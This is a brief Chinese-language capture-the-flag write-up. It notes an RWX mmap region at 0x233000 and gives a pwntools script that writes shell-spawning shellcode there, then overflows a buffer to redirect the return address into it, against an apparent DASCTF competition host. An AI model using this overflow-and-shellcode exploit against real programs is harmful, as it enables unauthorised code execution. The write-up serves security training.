

观察到存在以下函数，在地址0x233000的地址处有0x1000大小的分配空间，且权限为 7

7 代表可执行

mmap((void \*)0x233000, 0x1000uLL, 7, 34, -1, 0LL)


```python
from pwn import *
from LibcSearcher import *
context.log_level='debug'
context.arch='amd64'

p=remote("afc710626c9993079043f7b4.tcp-ctf2.dasctf.com", 9999, ssl=True)
# p=process('./d')
e=ELF('./d')

shellcode=asm(shellcraft.sh())
p.recvuntil(b'Hello my friend.Any gift for me?')
p.sendline(shellcode)
p.recvuntil(b'Anything else?')
p.sendline(cyclic(0x30)+p64(0)+p64(0x233000))

p.interactive()

```